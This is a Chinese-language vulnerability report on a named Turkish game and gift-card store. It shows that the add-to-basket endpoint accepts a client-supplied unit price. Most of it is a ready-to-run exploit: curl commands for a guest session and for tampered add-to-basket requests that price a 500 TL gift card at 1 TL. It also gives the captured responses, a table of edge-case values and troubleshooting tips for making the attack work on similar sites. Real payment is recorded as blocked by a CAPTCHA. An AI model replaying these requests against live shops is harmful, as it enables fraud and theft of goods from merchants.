# oyunfor.com 加购接口信任客户端单价 → 购物车/结算金额篡改

## 结论
`POST /basket/addBasket` 把客户端提交的 `tutar` 直接当作商品单价落库，服务端不回查商品真实价格、也不重算。
配合「免登录 + 无 CSRF token + 无 Turnstile」的同接口缺失鉴权，任意游客可把商品按任意正数小值加购，
且 `/sepetim` 与服务端结算摘要 `/hizlial` 均原样回显篡改后的金额。

两类商品都已实测成立：
- 普通商品：12.35 TL → 0.01 TL（3 件 0.03 TL）；
- **固定面额礼品卡（最直观）**：CarrefourSA 500 TL 面值卡 → 1 TL；200 件 → 2.00 TL，对应 100,000 TL 面值，面值/价格差约 1000 倍。

## 前置条件
- 任意游客会话：`GET /kayitol` → `Set-Cookie: PHPSESSID=<32hex>; path=/`（购物车与 PHPSESSID 绑定）
- 无需登录账号、无需 CSRF token、无需 Turnstile
- 一个在售商品的真实 `productID` 与其真实单价（先从商品页取基线，用于证明篡改发生了）
- 固定面额礼品卡的 `productID` 可从礼品卡分类页直接取（如 11526=CarrefourSA 500 TL，10319/10320=100 TL 面值）

## 复现步骤

### 0) 取游客会话
```
curl -sS -k --noproxy '*' -c cj.txt -D - https://<TARGET>/kayitol -o /dev/null
```
判据：响应头出现 `Set-Cookie: PHPSESSID=...`。

### 1) 基线（证明服务端原本认识真实价）
先用真实 `tutar` 加购一次，或直接读商品页价格；记录 `productPrice`（普通商品如 12.35 TL，500 TL 面值卡为 500.00）。

### 2) 篡改加购（普通商品）
```
curl -sS -k --noproxy '*' -b cj.txt -c cj.txt \
  -X POST 'https://<TARGET>/basket/addBasket' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Referer: https://<TARGET>/sepetim' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'productID=6043&productType=1&secenekler=[]&counts=3&tutar=0.01'
```
实测响应（HTTP/2 200）：
```json
[{"productID":"6043-1","productName":"1,000 Heads Among the Trees PC Key",
  "productPrice":"0.01","countP":3,"productType":1,"productTotalPrice":0.03, ...}]
```
同商品真实 `productPrice` 为 12.35；3 件只算 0.03 TL。

### 2b) 篡改加购（固定面额礼品卡，价差最大）
```
curl -sS -k --noproxy '*' -b cj.txt -c cj.txt \
  -X POST 'https://<TARGET>/basket/addBasket' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Referer: https://<TARGET>/sepetim' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'productID=11526&productType=1&secenekler[]=&counts=200&tutar=0.01'
```
实测响应（200）：
```json
[{"productName":"CarrefourSA Hediye Kartı 500 TL","productPrice":"0.01",
  "countP":200,"productTotalPrice":"2", ...}]
```
最小可复现：`productID=11526&counts=1&tutar=1` → `productPrice="1"`（500 TL 面值卡 1 TL）。
100 TL 面值卡：`productID=10319&counts=10&tutar=1` → `/sepetim` genelToplam 10.00 TL；`productID=10320&counts=1&tutar=1` → 1.00 TL。

### 3) 回读购物车页
```
curl -sS -k --noproxy '*' -b cj.txt https://<TARGET>/sepetim
```
判据（页面中）：
```
<input ... data-fiyat="0.01">
<div class="float-right genelToplam ">2.00 TL</div>     # 礼品卡 200 件
行项 name="CarrefourSA Hediye Kartı 500 TL"               # 商品行仍显示 500 TL 面值
```

### 4) 游客结算页直接使用篡改金额
```
curl -sS -k --noproxy '*' -b cj.txt https://<TARGET>/hizlial
```
判据（页面中）：
```
200 x 0.01 TL
<div class="price notranslate"> 2.00 TL          # Ödenecek Tutar
```
即服务端渲染的应付金额（Ödenecek Tutar）随客户端 `tutar` 变动，而商品行面值不变 —— 面值与结价彻底解耦。

## 变体 / 边界（实测）
| 请求 | 结果 |
|---|---|
| `tutar=0.01` | unit 0.01 / total 0.03 → 接受 |
| `tutar=0.009999` | unit 0.009999 / total 0.03 → 接受（亚分金额不取整） |
| `tutar=0.001` | unit 0.001 / genelToplam 回显 "0 TL" → 接受 |
| `tutar=0.5` | total 1.5 → 接受 |
| `tutar=999999` | total 2999997 → 接受（无上下限校验） |
| `tutar=1`（500 TL 面值卡） | productPrice="1"，/hizlial 1.00 TL → 接受 |
| `counts=100000` | countP=100000、productTotalPrice=1235000 → 接受 |
| `counts=9999999999999999999` | countP=9223372036854775807（PHP_INT_MAX 溢出），总额 1.1390864465516E+20 TL |
| `tutar=0` | 回退真实价（12.35 / 500.00 面值）→ 只信任正数客户端值 |
| `tutar=-1` | 普通商品：/sepetim 与 /hizlial 均 -1.00 TL；固定面额卡：/sepetim 行项提示「Ürün Fiyatı ... olarak güncellenmiştir」但 genelToplam 残留 -1.00 TL，/hizlial 显示面值（负值只在购物车总额制造不一致，不完整进入结算摘要） |
| 对照 `POST /basket/updateBasket` `adet=-1/0/1.5/abc` | 全部归一为 1 → 数量字段有校验，漏洞点确定在 addBasket 的 `tutar` 单价字段 |

## 判据总结
1. addBasket 的 JSON 响应里 `productPrice` / `productTotalPrice` 等于客户端传入值 → 服务端未重算；
2. `/sepetim` 的 `data-fiyat` 与 `genelToplam` 与篡改值一致 → 已落库，不是前端显示层伪造；
3. `/hizlial`（服务端渲染的结算摘要 / Ödenecek Tutar）同样采信 → 影响延伸到支付前的应付金额计算；
4. 固定面额商品上，「商品行显示面值 + 应付金额显示 1 TL/2 TL」这种同页不一致本身就是最强证据。

## 失败时的常见原因
- 用了不存在的 `productID` / 变体不匹配 `secenekler`、`productType` → 返回空数组或错误，先按商品页基线对齐参数形态（注意 `secenekler[]=` 与 `secenekler=[]` 两种写法都要试）；
- 目标同类站在 addBasket 前置了 CSRF token / Turnstile / 登录态 → 需先拿令牌或注册账号（与本站不同的独立缺口）；
- 出口代理/边缘层改写了响应，把挑战页当成 200 JSON → 先看 `-D -` 的 content-type 与 body 首字符；
- 金额被回退到真实价 → 试的是 0；改成正数小值（0.01 / 0.001 / 1）；
- 卡在 `/hizlial/step` 返回 403「Doğrulama başarısız」→ 是 Turnstile 闸门，不是本漏洞失败，分开记录。

## 影响与定性
- 服务端购物车与结算摘要金额被客户端控制 → 交易完整性（Integrity）破坏。固定面额礼品卡可按面值 1/500 ~ 1/1000 的价格加入待支付订单，属直接资金定价信任缺失；普通商品同样可比原价低 3 个数量级以上加购；
- 本条实测未完成真实低价支付：游客下单流程在第 0 步（`/hizlial/step` `cart_step=0`）被服务端 Turnstile 拦截（403 / 77B `{"status":0,"msg":"Doğrulama başarısız"}`），即使 xvfb headful Chromium 60s 内也未能铸出 `cf-turnstile-response`，属独立缺口，报告时需分开写「金额篡改已成立 / 实付与发卡未完成」。